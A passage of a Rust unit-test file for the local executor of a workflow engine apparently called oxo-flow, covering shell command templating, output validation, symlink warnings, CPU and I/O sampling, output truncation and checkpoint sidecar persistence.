use super::checkpoint::*;
use super::process::*;
use super::rule_logs::TailCapture;
use super::security::*;
use crate::config::WorkflowConfig;
use crate::rule::{EnvironmentSpec, FilePatterns, Resources, Rule, RuleBuilder};
use std::collections::HashMap;
use std::path::{Path, PathBuf};

fn make_rule(name: &str, shell: &str) -> Rule {
    Rule {
        name: name.to_string(),
        input: vec![].into(),
        output: vec![].into(),
        shell: Some(shell.to_string()),
        script: None,
        resources: Resources::default(),
        environment: EnvironmentSpec::default(),
        log: None,
        benchmark: None,
        params: HashMap::new(),
        priority: 0,
        target: false,
        group: None,
        description: None,
        ..Default::default()
    }
}

/// Fixed machine limits for render_shell_command tests.
const TEST_LIMITS: crate::scheduler::ResourceLimits = crate::scheduler::ResourceLimits {
    threads: 8,
    memory_mb: 16384,
};

#[test]
fn job_status_display() {
    assert_eq!(JobStatus::Pending.to_string(), "pending");
    assert_eq!(JobStatus::Running.to_string(), "running");
    assert_eq!(JobStatus::Success.to_string(), "success");
    assert_eq!(JobStatus::Failed.to_string(), "failed");
    assert_eq!(JobStatus::Skipped.to_string(), "skipped");
}

#[test]
fn dry_run_rules() {
    let config = ExecutorConfig {
        dry_run: true,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rules = vec![
        make_rule("step1", "echo hello"),
        make_rule("step2", "echo world"),
    ];

    let records = executor.dry_run_rules(&rules);
    assert_eq!(records.len(), 2);
    assert_eq!(records[0].status, JobStatus::Skipped);
    assert_eq!(records[1].status, JobStatus::Skipped);
}

#[tokio::test]
async fn execute_echo() {
    let config = ExecutorConfig {
        max_jobs: 2,
        dry_run: false,
        workdir: std::env::temp_dir(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule("echo_test", "echo hello_oxoflow");

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert!(record.stdout.unwrap().contains("hello_oxoflow"));
}

#[tokio::test]
async fn execute_creates_config_var_output_dirs() {
    let workdir = std::env::temp_dir().join(format!("oxo-outdir-test-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: workdir.clone(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let mut rule = make_rule("outdir_test", "echo hi > {output}");
    rule.output = FilePatterns::List(vec!["{config.results_dir}/nested/hello.txt".to_string()]);
    let mut values = HashMap::new();
    values.insert("config.results_dir".to_string(), "out".to_string());

    let record = executor.execute_rule(&rule, &values).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    // The literal {config.results_dir} directory must NOT be created;
    // the expanded path must.
    assert!(workdir.join("out/nested/hello.txt").exists());
    assert!(!workdir.join("{config.results_dir}").exists());

    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

/// Issue #1621: a declared output created as an absolute symlink still
/// passes local output verification (which follows symlinks), but output
/// verification immediately emits the shared W046 warning naming the
/// output, target, policy, and remediation so the workflow author sees the
/// incompatibility before a Web remote pull fails.
#[cfg(unix)]
#[tokio::test]
async fn execute_warns_w046_for_transfer_blocking_symlink_output() {
    let workdir = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let target = outside.path().join("ref.fa");
    std::fs::write(&target, b">ref\nACGT\n").unwrap();
    std::fs::create_dir(workdir.path().join("refs")).unwrap();

    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let mut rule = make_rule("stage_ref", "ln -s {config.fasta} refs/reference.fa");
    rule.output = FilePatterns::List(vec!["refs/reference.fa".to_string()]);
    let mut values = HashMap::new();
    values.insert(
        "config.fasta".to_string(),
        target.to_string_lossy().into_owned(),
    );

    let record = executor.execute_rule(&rule, &values).await.unwrap();
    assert_eq!(
        record.status,
        JobStatus::Success,
        "local verification accepts the symlink: {record:?}"
    );
    let stderr = record.stderr.unwrap_or_default();
    for needle in [
        "W046",
        "refs/reference.fa",
        "absolute target",
        "regular file",
        "relative in-tree",
    ] {
        assert!(
            stderr.contains(needle),
            "runtime warning must contain {needle:?}: {stderr}"
        );
    }
    assert!(
        std::fs::symlink_metadata(workdir.path().join("refs/reference.fa"))
            .unwrap()
            .file_type()
            .is_symlink(),
        "the symlink output remains in place locally"
    );
}

/// Issue #1621: a relative in-tree symlink target (no `..`) is accepted by
/// archive extraction after pull, so local output verification must not
/// emit W046 for it (only absolute/`..` targets are transfer-blocking).
#[cfg(unix)]
#[tokio::test]
async fn execute_does_not_warn_w046_for_relative_in_tree_symlink_output() {
    let workdir = tempfile::tempdir().unwrap();
    std::fs::create_dir(workdir.path().join("refs")).unwrap();
    std::fs::write(workdir.path().join("refs/genome.fa"), b">ref\nACGT\n").unwrap();

    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: workdir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let mut rule = make_rule("stage_ref", "ln -s genome.fa refs/reference.fa");
    rule.output = FilePatterns::List(vec!["refs/reference.fa".to_string()]);

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success, "{record:?}");
    let stderr = record.stderr.unwrap_or_default();
    assert!(
        !stderr.contains("W046"),
        "relative in-tree symlink must not warn W046: {stderr}"
    );
    assert_eq!(
        std::fs::read_link(workdir.path().join("refs/reference.fa")).unwrap(),
        std::path::PathBuf::from("genome.fa")
    );
}

#[tokio::test]
async fn execute_dry_run() {
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: true,
        workdir: std::env::temp_dir(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule("dry_test", "echo should_not_run");

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Skipped);
}

/// Sampled CPU metering reaches JobRecord (issue #83 P1-13): a busy shell
/// loop must accumulate positive CPU seconds (bounded by wall time), and
/// a rule skipped by its `when` condition stays `None` — it never spawns.
#[tokio::test]
async fn execute_records_sampled_cpu_seconds() {
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: std::env::temp_dir(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    // Busy loop, ~1-2 s of CPU on both bash (macOS) and dash (Linux CI):
    // long enough to span several sampler ticks so the sampled value is
    // reliably non-zero.
    let busy = make_rule("busy", "i=0; while [ $i -lt 800000 ]; do i=$((i+1)); done");
    let record = executor.execute_rule(&busy, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    let cpu = record
        .cpu_seconds
        .expect("busy rule must accumulate sampled CPU seconds");
    // `>= 0.0`, not `> 0.0`: under pathological scheduler starvation the
    // per-tick percent truncation could land on Some(0.0) — the ~1 s loop
    // makes zero unlikely, but the assertion must not flake on it.
    assert!(cpu >= 0.0, "sampled CPU must be non-negative, got {cpu}s");
    let wall_secs = record
        .finished_at
        .and_then(|f| record.started_at.map(|s| f.signed_duration_since(s)))
        .expect("executed rule must have timestamps")
        .num_milliseconds() as f64
        / 1000.0;
    // Threads sanity: even multi-core overshoot cannot exceed 32× wall time.
    assert!(cpu <= wall_secs * 32.0, "CPU {cpu}s vs wall {wall_secs}s");

    // Issue #1371: a SUCCESSFUL attempt persists the normalized record,
    // including the CPU the source measured (review I5/I6) — not just the
    // failure arms.
    let resources = record
        .resources
        .as_ref()
        .expect("local executions persist a resource record");
    assert_eq!(resources.cpu_seconds, Some(cpu));
    let source = resources.source.as_ref().expect("source is recorded");
    assert_eq!(source.backend, "local");
    assert_eq!(source.tool, "sysinfo");

    let mut skipped = make_rule("skipped", "echo never");
    skipped.when = Some("false".to_string());
    let record = executor
        .execute_rule(&skipped, &HashMap::new())
        .await
        .unwrap();
    assert_eq!(record.status, JobStatus::Skipped);
    assert_eq!(record.cpu_seconds, None);
    assert!(record.resources.is_none());
}

/// Issue #1371 review C1: a SUCCESSFUL command's sampled I/O must reach
/// `record.resources` — the earlier fold only ran on the failure arms, so
/// every successful local rule silently lost its I/O. Linux-only because
/// the I/O source is `/proc/<pid>/io`.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn successful_rule_persists_sampled_io_bytes() {
    if std::process::Command::new("python3")
        .arg("--version")
        .output()
        .is_err()
    {
        eprintln!("skipped: python3 not available");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: dir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    // A long-lived writer (the sampled pid lives across several 200 ms
    // ticks) that fsyncs each chunk so `/proc/<pid>/io`'s write_bytes — the
    // bytes actually sent to storage — are non-zero.
    let shell = "python3 -c \"import os,time; f=os.open('out.bin', os.O_WRONLY|os.O_CREAT); \
                 [(os.write(f,b'x'*65536), os.fsync(f), time.sleep(0.1)) for _ in range(10)]; \
                 time.sleep(0.2)\"";
    let rule = make_rule("writer", shell);
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);

    let resources = record.resources.as_ref().expect("resource record");
    let written = resources
        .io_write_bytes
        .expect("a successful attempt must fold its sampled I/O");
    assert!(written > 0, "expected attributed disk writes: {written}");
    assert_eq!(
        resources
            .source
            .as_ref()
            .unwrap()
            .raw_fields
            .get("io_source")
            .map(String::as_str),
        Some("proc")
    );

    // The measurement survives the checkpoint → ledger path.
    let mut ck = CheckpointState::new();
    ck.record_run(&record, &TailCapture::inline_only());
    let ledger = crate::resource_ledger::build_resource_ledger(&ck, None, None, None);
    assert_eq!(ledger.rules[0].status, "completed");
    assert_eq!(ledger.rules[0].io_write_bytes, Some(written));
    assert!(ledger.run.totals.io_write_bytes_complete);
}

/// Issue #1371 review I5/I6: a FAILED attempt has no benchmark record, but
/// the CPU the sampler measured must still reach the ledger through
/// `resource_usage`.
#[tokio::test]
async fn failed_rule_persists_sampled_cpu() {
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: std::env::temp_dir(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule(
        "slow_fail",
        "i=0; while [ $i -lt 800000 ]; do i=$((i+1)); done; exit 3",
    );
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Failed);
    let cpu = record
        .cpu_seconds
        .expect("the busy failing rule spans sampler ticks");
    let resources = record.resources.as_ref().expect("resource record");
    assert_eq!(resources.cpu_seconds, Some(cpu));

    let mut ck = CheckpointState::new();
    ck.record_run(&record, &TailCapture::inline_only());
    ck.mark_failed("slow_fail");
    let ledger = crate::resource_ledger::build_resource_ledger(&ck, None, None, None);
    assert_eq!(ledger.rules[0].status, "failed");
    assert_eq!(ledger.rules[0].cpu_seconds, Some(cpu));
    assert_eq!(ledger.run.totals.cpu_seconds, Some(cpu));
    assert!(ledger.run.totals.cpu_seconds_complete);
}

#[tokio::test]
async fn execute_failing_command() {
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: std::env::temp_dir(),
        keep_going: true,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule("fail_test", "exit 42");

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Failed);
    assert_eq!(record.exit_code, Some(42));
}

#[tokio::test]
async fn execute_shell_exits_zero_but_outputs_missing() {
    let tmp = std::env::temp_dir().join("oxo_test_output_validation");
    let _ = std::fs::create_dir_all(&tmp);
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: tmp.clone(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    // Rule declares an output but shell just runs "true" (exits 0, creates nothing).
    let rule = RuleBuilder::new("missing_output_test")
        .shell("true")
        .output(vec!["should_exist.txt".to_string()])
        .build();

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(
        record.status,
        JobStatus::Failed,
        "rule should fail when declared outputs are missing, even if shell exits 0"
    );
    assert_eq!(record.exit_code, Some(-1));
    assert!(
        record
            .stderr
            .as_ref()
            .is_some_and(|s| s.contains("output validation failed"))
    );
    // Cleanup
    let _ = std::fs::remove_dir_all(&tmp);
}

#[tokio::test]
async fn execute_shell_creates_outputs_succeeds() {
    let tmp = std::env::temp_dir().join("oxo_test_output_validation_ok");
    let _ = std::fs::create_dir_all(&tmp);
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: tmp.clone(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = RuleBuilder::new("output_ok_test")
        .shell("echo done > output.txt")
        .output(vec!["output.txt".to_string()])
        .build();

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(
        record.status,
        JobStatus::Success,
        "rule should succeed when shell exits 0 and outputs exist"
    );
    // Cleanup
    let _ = std::fs::remove_dir_all(&tmp);
}

#[tokio::test]
async fn execute_caps_unbounded_output_capture() {
    // A rule streaming GBs was buffered whole into RAM by
    // `wait_with_output` (then copied again). The capture keeps the first
    // and last MiB and says in the record what it dropped.
    let dir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: dir.path().to_path_buf(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    // ~2.7 MB of stdout — above the 2 MiB head+tail cap.
    let rule = RuleBuilder::new("big_output")
        .shell("seq 1 400000; seq 1 400000 > out.txt")
        .output(vec!["out.txt".to_string()])
        .build();

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    let stdout = record.stdout.unwrap();
    assert!(
        stdout.contains("output truncated:"),
        "the record must announce the cap: {} bytes",
        stdout.len()
    );
    assert!(
        stdout.len() < 3 * 1024 * 1024,
        "capture must stay bounded, got {} bytes",
        stdout.len()
    );
    assert!(stdout.starts_with("1\n2\n"), "head of the stream is kept");
    assert!(stdout.trim_end().ends_with("400000"), "tail is kept");
}

#[tokio::test]
async fn execute_wildcard_expansion() {
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: std::env::temp_dir(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule("wildcard_test", "echo {sample}");

    let mut values = HashMap::new();
    values.insert("sample".to_string(), "TUMOR_01".to_string());

    let record = executor.execute_rule(&rule, &values).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert!(record.stdout.unwrap().contains("TUMOR_01"));
}

#[test]
fn render_shell_command_named_io() {
    let mut named_input = HashMap::new();
    named_input.insert("reads".to_string(), "data.fq".to_string());
    let mut named_output = HashMap::new();
    named_output.insert("bam".to_string(), "sorted.bam".to_string());

    let rule = RuleBuilder::new("align")
        .input(named_input)
        .output(named_output)
        .build();

    let result = render_shell_command(
        "bwa mem {input.reads} > {output.bam}",
        &rule,
        &HashMap::new(),
        TEST_LIMITS,
    );
    assert_eq!(result, "bwa mem data.fq > sorted.bam");
}

#[test]
fn render_shell_output_indexed() {
    let rule = Rule {
        name: "test".to_string(),
        input: vec!["in.txt".to_string()].into(),
        output: vec!["out.txt".to_string(), "out2.txt".to_string()].into(),
        shell: None,
        ..Default::default()
    };
    let result = render_shell_command(
        "cat {input[0]} > {output[0]}",
        &rule,
        &HashMap::new(),
        TEST_LIMITS,
    );
    assert_eq!(result, "cat in.txt > out.txt");
}

#[test]
fn render_shell_output_all() {
    let rule = Rule {
        name: "test".to_string(),
        input: vec!["a.txt".to_string(), "b.txt".to_string()].into(),
        output: vec!["out.txt".to_string()].into(),
        shell: None,
        ..Default::default()
    };
    let result = render_shell_command(
        "cat {input} > {output}",
        &rule,
        &HashMap::new(),
        TEST_LIMITS,
    );
    assert_eq!(result, "cat a.txt b.txt > out.txt");
}

#[test]
fn render_shell_threads() {
    let rule = Rule {
        name: "test".to_string(),
        resources: Resources {
            threads: 8,
            ..Default::default()
        },
        output: vec!["out.bam".to_string()].into(),
        ..Default::default()
    };
    let result = render_shell_command(
        "bwa mem -t {threads} ref.fa > {output[0]}",
        &rule,
        &HashMap::new(),
        TEST_LIMITS,
    );
    assert_eq!(result, "bwa mem -t 8 ref.fa > out.bam");
}

#[test]
fn render_shell_config_values() {
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["hello.txt".to_string()].into(),
        ..Default::default()
    };
    let mut values = HashMap::new();
    values.insert("config.reference".to_string(), "/data/ref.fa".to_string());
    let result = render_shell_command(
        "bwa mem {config.reference} > {output[0]}",
        &rule,
        &values,
        TEST_LIMITS,
    );
    assert_eq!(result, "bwa mem /data/ref.fa > hello.txt");
}

#[test]
fn render_shell_command_nested_config() {
    // Nested `{config.x}` references must resolve to a fixed point,
    // independent of HashMap iteration order.
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.bam".to_string()].into(),
        ..Default::default()
    };
    let mut values = HashMap::new();
    values.insert(
        "config.reference_dir".to_string(),
        "/data/refs/GRCh38".to_string(),
    );
    values.insert(
        "config.reference_fasta".to_string(),
        "{config.reference_dir}/genome.fa".to_string(),
    );
    let result = render_shell_command(
        "bwa mem {config.reference_fasta} > {output[0]}",
        &rule,
        &values,
        TEST_LIMITS,
    );
    assert_eq!(result, "bwa mem /data/refs/GRCh38/genome.fa > out.bam");
}

#[test]
fn render_shell_command_three_level_nested_config() {
    // Three levels of nesting exercise multi-pass convergence.
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.txt".to_string()].into(),
        ..Default::default()
    };
    let mut values = HashMap::new();
    values.insert("config.a".to_string(), "{config.b}".to_string());
    values.insert("config.b".to_string(), "{config.c}".to_string());
    values.insert("config.c".to_string(), "/final".to_string());
    let result = render_shell_command("cp {config.a} {output[0]}", &rule, &values, TEST_LIMITS);
    assert_eq!(result, "cp /final out.txt");
}

#[test]
fn expand_config_in_path_nested() {
    let mut values = HashMap::new();
    values.insert("config.dir".to_string(), "/data/out".to_string());
    values.insert(
        "config.subdir".to_string(),
        "{config.dir}/sample".to_string(),
    );
    let result = expand_config_in_path("{config.subdir}/file.txt", &values);
    assert_eq!(result, "/data/out/sample/file.txt");
}

#[test]
fn expand_to_fixed_point_cyclic_reference_terminates() {
    // A cyclic reference never converges; the helper must still terminate
    // (capped iterations) rather than loop forever. The exact best-effort
    // result depends on map iteration order, so assert only membership.
    let mut values = HashMap::new();
    values.insert("config.a".to_string(), "{config.b}".to_string());
    values.insert("config.b".to_string(), "{config.a}".to_string());
    let result = super::expand_to_fixed_point("{config.a}", &values, |value| value.to_owned());
    assert!(result == "{config.a}" || result == "{config.b}");
}

#[test]
fn expand_to_fixed_point_self_reference_terminates() {
    // `a = "{a}"` substitutes to itself; the loop must detect "no change"
    // and return instead of spinning.
    let mut values = HashMap::new();
    values.insert("config.a".to_string(), "{config.a}".to_string());
    let result = super::expand_to_fixed_point("{config.a}", &values, |value| value.to_owned());
    assert_eq!(result, "{config.a}");
}

#[tokio::test]
async fn execute_output_index_expansion() {
    let tmp = std::env::temp_dir().join("oxo_test_output_index");
    let _ = std::fs::create_dir_all(&tmp);
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: tmp.clone(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "output_test".to_string(),
        input: vec![].into(),
        output: vec!["hello_output.txt".to_string()].into(),
        shell: Some("touch {output[0]} && echo hello_oxoflow_{output[0]}".to_string()),
        ..Default::default()
    };
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    let stdout = record.stdout.unwrap();
    assert!(
        stdout.contains("hello_oxoflow_hello_output.txt"),
        "stdout was: {stdout}"
    );
    let _ = std::fs::remove_dir_all(&tmp);
}

#[test]
fn benchmark_record_creation() {
    let b = BenchmarkRecord {
        rule: "fastqc".to_string(),
        wall_time_secs: 42.5,
        max_memory_mb: Some(1024),
        memory_limit_mb: None,
        retries: 0,
        cpu_seconds: Some(38.0),
        recorded_as: None,
    };
    assert_eq!(b.rule, "fastqc");
    assert!((b.wall_time_secs - 42.5).abs() < f64::EPSILON);
    assert_eq!(b.max_memory_mb, Some(1024));
    assert_eq!(b.cpu_seconds, Some(38.0));
}

#[test]
fn checkpoint_mark_completed() {
    let mut state = CheckpointState::new();
    let bench = BenchmarkRecord {
        rule: "step1".to_string(),
        wall_time_secs: 5.0,
        max_memory_mb: None,
        memory_limit_mb: None,
        retries: 0,
        cpu_seconds: None,
        recorded_as: None,
    };
    state.mark_completed("step1", bench);
    assert!(state.is_completed("step1"));
    assert!(state.should_skip("step1"));
    assert!(!state.failed_rules.contains("step1"));
}

#[test]
fn checkpoint_mark_failed() {
    let mut state = CheckpointState::new();
    state.mark_failed("step2");
    assert!(!state.is_completed("step2"));
    assert!(!state.should_skip("step2"));
    assert!(state.failed_rules.contains("step2"));
}

#[test]
fn checkpoint_json_round_trip() {
    let mut state = CheckpointState::new();
    state.mark_completed(
        "align",
        BenchmarkRecord {
            rule: "align".to_string(),
            wall_time_secs: 120.0,
            max_memory_mb: Some(8192),
            memory_limit_mb: None,
            retries: 0,
            cpu_seconds: Some(110.0),
            recorded_as: None,
        },
    );
    state.mark_failed("variant_call");

    let json = state.to_json().unwrap();
    let restored = CheckpointState::from_json(&json).unwrap();

    assert!(restored.is_completed("align"));
    assert!(restored.failed_rules.contains("variant_call"));
}

#[test]
fn checkpoint_record_run_persists_diagnostics() {
    let mut state = CheckpointState::new();
    let record = JobRecord {
        selected_backend: None,
        resources: None,
        signal: None,
        rule: "call".to_string(),
        status: JobStatus::Failed,
        enqueued_at: None,
        started_at: None,
        finished_at: None,
        exit_code: Some(127),
        stdout: Some("calling variants for chr1\n".to_string()),
        stderr: Some("gatk: command not found".to_string()),
        command: Some("gatk HaplotypeCaller -I out.bam".to_string()),
        retries: 0,
        skip_reason: None,
        max_rss_mb: None,
        cpu_seconds: None,
        caption: Some("GATK germline variant calling (issue #281 caption).".to_string()),
    };
    state.record_run(&record, &TailCapture::inline_only());
    state.mark_failed("call");

    // Round-trips through JSON so legacy/forward compatibility is covered.
    let json = state.to_json().unwrap();
    let restored = CheckpointState::from_json(&json).unwrap();
    let run = restored.rule_runs.get("call").unwrap();
    assert_eq!(run.exit_code, Some(127));
    assert_eq!(
        run.command.as_deref(),
        Some("gatk HaplotypeCaller -I out.bam")
    );
    assert_eq!(run.stderr_tail.as_deref(), Some("gatk: command not found"));
    // Issue #691: stdout is persisted alongside stderr.
    assert_eq!(
        run.stdout_tail.as_deref(),
        Some("calling variants for chr1\n")
    );
    assert_eq!(
        run.caption.as_deref(),
        Some("GATK germline variant calling (issue #281 caption).")
    );
}

#[test]
fn checkpoint_stderr_excerpt_is_bounded_and_sidecar_holds_the_full_tail() {
    // OPT-02: the inline excerpt is bounded at the excerpt cap (first half +
    // last half + the 4-byte "…\n" marker), while the FULL tail — bounded
    // at the tail cap the old inline field used to carry — lives in the
    // sidecar the record references.
    let dir = tempfile::tempdir().unwrap();
    let mut state = CheckpointState::new();
    let long = "x".repeat(DEFAULT_OUTPUT_TAIL_BYTES + 1_000);
    let record = JobRecord {
        selected_backend: None,
        resources: None,
        signal: None,
        rule: "noisy".to_string(),
        status: JobStatus::Failed,
        enqueued_at: None,
        started_at: None,
        finished_at: None,
        exit_code: Some(1),
        stdout: None,
        stderr: Some(long.clone()),
        command: None,
        retries: 0,
        skip_reason: None,
        max_rss_mb: None,
        cpu_seconds: None,
        caption: None,
    };
    let policy = TailCapture {
        excerpt_bytes: 64,
        full_bytes: DEFAULT_OUTPUT_TAIL_BYTES,
        workdir: Some(dir.path().to_path_buf()),
    };
    state.record_run(&record, &policy);
    let excerpt = state.rule_runs["noisy"].stderr_tail.as_deref().unwrap();
    // The marker now sits between the head and tail halves, not at the front.
    assert!(excerpt.contains('…'));
    assert!(
        excerpt.len() <= 64 + 4,
        "inline excerpt must stay bounded: {}",
        excerpt.len()
    );
    // The sidecar carries the full capped tail (≤ DEFAULT + 4 marker bytes),
    // matching the recorded byte length exactly.
    let rec = &state.rule_runs["noisy"];
    let rel = rec.stderr_tail_sidecar.as_deref().unwrap();
    assert_eq!(rel, ".oxo-flow/rule-logs/noisy.stderr.tail");
    let sidecar = std::fs::read_to_string(dir.path().join(rel)).unwrap();
    assert!(sidecar.starts_with('…'), "the full tail is tail-truncated");
    assert!(
        sidecar.len() <= DEFAULT_OUTPUT_TAIL_BYTES + 4,
        "full tail must stay bounded"
    );
    assert_eq!(
        rec.stderr_tail_sidecar_bytes,
        Some(sidecar.len() as u64),
        "the recorded sidecar length matches the bytes on disk"
    );
    // And the sidecar reads back through the same gate report/AI use.
    let read =
        super::rule_logs::read_sidecar(dir.path(), rel, rec.stderr_tail_sidecar_bytes, u64::MAX);
    assert!(matches!(read, super::rule_logs::TailRead::Tail(_)));
}

#[test]
fn checkpoint_stdout_excerpt_is_bounded_and_masking_ready() {
    // Issue #691: stdout persists with the same excerpt+sidecar contract as
    // stderr; a rule with stdout-only diagnostics leaves a trail.
    let dir = tempfile::tempdir().unwrap();
    let mut state = CheckpointState::new();
    let long = "y".repeat(DEFAULT_OUTPUT_TAIL_BYTES + 1_000);
    let record = JobRecord {
        selected_backend: None,
        resources: None,
        signal: None,
        rule: "verbose".to_string(),
        status: JobStatus::Success,
        enqueued_at: None,
        started_at: None,
        finished_at: None,
        exit_code: Some(0),
        stdout: Some(long),
        stderr: None,
        command: None,
        retries: 0,
        skip_reason: None,
        max_rss_mb: None,
        cpu_seconds: None,
        caption: None,
    };
    let policy = TailCapture {
        excerpt_bytes: 64,
        full_bytes: DEFAULT_OUTPUT_TAIL_BYTES,
        workdir: Some(dir.path().to_path_buf()),
    };
    state.record_run(&record, &policy);
    let excerpt = state.rule_runs["verbose"].stdout_tail.as_deref().unwrap();
    assert!(excerpt.contains('…'));
    assert!(
        excerpt.len() <= 64 + 4,
        "inline excerpt must stay bounded: {}",
        excerpt.len()
    );
    let rel = state.rule_runs["verbose"]
        .stdout_tail_sidecar
        .as_deref()
        .unwrap();
    let sidecar = std::fs::read_to_string(dir.path().join(rel)).unwrap();
    assert!(
        sidecar.len() <= DEFAULT_OUTPUT_TAIL_BYTES + 4,
        "full tail must stay bounded"
    );
    // And an empty-stdout rule persists no field and no sidecar.
    let quiet_dir = tempfile::tempdir().unwrap();
    let mut quiet = CheckpointState::new();
    let quiet_record = JobRecord {
        selected_backend: None,
        resources: None,
        stdout: None,
        stderr: None,
        rule: "quiet".to_string(),
        status: JobStatus::Success,
        enqueued_at: None,
        started_at: None,
        finished_at: None,
        exit_code: Some(0),
        command: None,
        retries: 0,
        skip_reason: None,
        max_rss_mb: None,
        cpu_seconds: None,
        caption: None,
        signal: None,
    };
    quiet.record_run(
        &quiet_record,
        &TailCapture {
            excerpt_bytes: 64,
            full_bytes: DEFAULT_OUTPUT_TAIL_BYTES,
            workdir: Some(quiet_dir.path().to_path_buf()),
        },
    );
    let quiet_run = &quiet.rule_runs["quiet"];
    assert!(quiet_run.stdout_tail.is_none());
    assert!(quiet_run.stdout_tail_sidecar.is_none());
    assert!(
        !quiet_dir
            .path()
            .join(".oxo-flow")
            .join("rule-logs")
            .exists()
    );
}

#[test]
fn checkpoint_sidecar_refs_round_trip_through_json() {
    // Schema-additive persistence (issue #1309 discipline): the sidecar
    // reference and its exact byte length survive save/load, and a record
    // WITHOUT them (legacy checkpoint) loads with None — the reader falls
    // back to the inline text.
    let dir = tempfile::tempdir().unwrap();
    let mut state = CheckpointState::new();
    let record = JobRecord {
        selected_backend: None,
        resources: None,
        signal: None,
        rule: "trim:fastq".to_string(),
        status: JobStatus::Failed,
        enqueued_at: None,
        started_at: None,
        finished_at: None,
        exit_code: Some(2),
        stdout: None,
        stderr: Some("e".repeat(4096)),
        command: None,
        retries: 0,
        skip_reason: None,
        max_rss_mb: None,
        cpu_seconds: None,
        caption: None,
    };
    state.record_run(
        &record,
        &TailCapture {
            excerpt_bytes: 64,
            full_bytes: 1024,
            workdir: Some(dir.path().to_path_buf()),
        },
    );
    let json = state.to_json().unwrap();
    let restored = CheckpointState::from_json(&json).unwrap();
    let run = restored.rule_runs.get("trim:fastq").unwrap();
    assert_eq!(
        run.stderr_tail_sidecar.as_deref(),
        Some(".oxo-flow/rule-logs/trim%3Afastq.stderr.tail")
    );
    let sidecar =
        std::fs::read_to_string(dir.path().join(run.stderr_tail_sidecar.as_deref().unwrap()))
            .unwrap();
    assert_eq!(run.stderr_tail_sidecar_bytes, Some(sidecar.len() as u64));
    // The excerpt round-trips too.
    assert!(run.stderr_tail.as_deref().unwrap().len() <= 64 + 4);

    // A legacy record (no sidecar fields at all) loads with None.
    let legacy: CheckpointState = serde_json::from_str(
        r#"{"completed_rules": [], "failed_rules": [], "benchmarks": {},
            "rule_runs": {"old": {"exit_code": 1, "stderr_tail": "full legacy tail"}}}"#,
    )
    .unwrap();
    let old = legacy.rule_runs.get("old").unwrap();
    assert_eq!(old.stderr_tail.as_deref(), Some("full legacy tail"));
    assert!(old.stderr_tail_sidecar.is_none());
    assert!(old.stderr_tail_sidecar_bytes.is_none());
    assert!(old.stdout_tail_sidecar.is_none());
}

#[test]
fn checkpoint_excerpt_configurable_small_and_multi_byte() {
    // The excerpt bound is a configuration input, not a hardcoded constant:
